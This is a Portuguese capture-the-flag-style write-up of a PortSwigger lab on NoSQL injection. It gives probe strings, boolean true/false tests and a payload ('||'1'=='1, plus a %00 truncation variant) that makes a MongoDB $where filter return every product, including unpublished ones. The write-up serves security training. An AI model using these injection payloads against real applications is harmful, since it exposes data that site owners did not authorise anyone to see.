# Lab 01 — Detecting NoSQL Injection

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-detection  
**Categoria:** NoSQL Injection

## Objetivo
Identificar e confirmar injeção NoSQL em filtros de categoria de produto, depois explorar para exibir todos os produtos incluindo os não publicados.

## Vulnerabilidade
O parâmetro `category` na query string é inserido diretamente em uma query MongoDB sem sanitização. Isso permite injetar operadores e condições JavaScript diretamente na query do banco de dados. A aplicação usa queries do tipo `this.category == 'VALOR'` no contexto de `$where`, o que permite injetar condições arbitrárias.

## Passos para resolver
1. Acesse a loja e observe o filtro de categoria: `/filter?category=Gifts`.
2. Injete aspas simples para testar sintaxe:
   ```
   /filter?category=Gifts'
   ```
   Erro de servidor confirma vulnerabilidade de sintaxe.
3. Escape para confirmar processamento:
   ```
   /filter?category=Gifts\'
   ```
   Resposta normal — input está sendo processado.
4. Teste condição falsa (menos produtos):
   ```
   /filter?category=Gifts' && 0 && 'x
   ```
5. Teste condição verdadeira (produtos normais):
   ```
   /filter?category=Gifts' && 1 && 'x
   ```
6. Envie o payload final para exibir todos os produtos.

## Payload / Script

**Fuzz string de detecção MongoDB:**
```
'"`{ ;$Foo} $Foo \xYZ
```

**Testes de confirmação:**
```
/filter?category=Gifts'                    → erro (sintaxe quebrada)
/filter?category=Gifts\'                   → normal (escape funciona)
/filter?category=Gifts' && 0 && 'x        → menos produtos (false)
/filter?category=Gifts' && 1 && 'x        → produtos normais (true)
```

**Payload para exibir TODOS os produtos (incluindo não publicados):**
```
/filter?category=Gifts'||'1'=='1
```

Query resultante no MongoDB:
```javascript
this.category == 'Gifts'||'1'=='1'
// Sempre verdadeiro — retorna todos os documentos
```

**Variação com null byte para truncar query:**
```
/filter?category=Gifts'%00
```

## Por que funciona
O MongoDB suporta queries JavaScript via operador `$where`. Quando o valor do parâmetro `category` é inserido diretamente na string da query sem sanitização, o atacante pode injetar operadores JavaScript adicionais. O payload `'||'1'=='1` fecha a string original com `'`, adiciona um operador OR `||`, e inclui uma condição sempre verdadeira `'1'=='1`. Como qualquer valor `OR true` é sempre `true`, a query retorna todos os documentos da coleção, independente da categoria ou status de publicação. O null byte `%00` pode truncar a query em algumas implementações, ignorando condições subsequentes.
